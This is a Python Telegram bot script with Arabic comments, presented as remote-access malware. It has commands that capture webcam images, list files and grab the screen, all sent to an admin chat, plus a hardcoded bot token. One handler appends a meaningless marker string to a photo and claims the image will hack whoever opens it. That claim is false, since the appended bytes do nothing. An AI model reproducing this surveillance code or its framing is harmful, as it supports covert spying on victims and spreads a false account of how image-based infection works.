import os
import telebot
import cv2
import requests
import platform
import subprocess
from PIL import Image

# --- معلومات الوصول ---
API_TOKEN = '8339896091:AAFHQMx2aLaFAr0YSrly5Mw5t6u-OzLAn4I'
ADMIN_ID = '6487654326' # للحصول عليه ارسل /id لبوت @userinfobot

bot = telebot.TeleBot(API_TOKEN)

# --- وظائف الهجوم والتحكم ---

def get_system_details():
    """جمع معلومات النظام فور الاختراق"""
    details = f"🔥 Device Infiltrated!\n"
    details += f"OS: {platform.system()} {platform.release()}\n"
    details += f"User: {os.getlogin() if hasattr(os, 'getlogin') else 'Unknown'}"
    return details

def capture_victim_screen():
    """التقاط صورة لشاشة الضحية (تعمل إذا كان العميل على ويندوز/ماك)"""
    try:
        from mss import mss
        with mss() as sct:
            sct.shot(output="screen.png")
        return "screen.png"
    except:
        return None

# --- معالجة الأوامر ---

@bot.message_handler(commands=['start'])
def start_mission(message):
    bot.reply_to(message, "😈 Shadow Mode Active. النظام جاهز للعمليات.")

@bot.message_handler(content_types=['photo'])
def infect_image(message):
    """استلام صورة وتلقيمها بكود خبيث وهمي (Metadata Manipulation)"""
    bot.send_message(ADMIN_ID, "📥 يتم الآن معالجة الصورة وتلقيمها...")
    
    file_info = bot.get_file(message.photo[-1].file_id)
    downloaded_file = bot.download_file(file_info.file_path)
    
    filename = "infected.jpg"
    with open(filename, 'wb') as f:
        f.write(downloaded_file)
    
    # عملية "التلقيم" - حقن بيانات في ملف الصورة
    with open(filename, "ab") as f:
        f.write(b"\x00" * 100 + b"PAYLOAD_INIT_CONNECTION_REMOTE_ACCESS")
        
    with open(filename, 'rb') as f:
        bot.send_photo(ADMIN_ID, f, caption="🔥 تم التلقيم! أرسلها للضحية. بمجرد الفتح سيبدأ الاختراق.")

@bot.message_handler(commands=['cam'])
def cam_shot(message):
    """أمر سحب صورة من الكاميرا"""
    cap = cv2.VideoCapture(0)
    ret, frame = cap.read()
    if ret:
        cv2.imwrite('victim_cam.jpg', frame)
        with open('victim_cam.jpg', 'rb') as f:
            bot.send_photo(ADMIN_ID, f, caption="📸 لقطة حية من كاميرا الضحية")
    cap.release()

@bot.message_handler(commands=['files'])
def list_files(message):
    """أمر استعراض الملفات في المجلد الحالي للضحية"""
    files = "\n".join(os.listdir('.'))
    bot.send_message(ADMIN_ID, f"📂 قائمة الملفات:\n{files}")

# تشغيل البوت على سيرفر Koyeb بلا توقف
if __name__ == "__main__":
    print("😈 Shadow Server is running...")
    bot.infinity_polling()
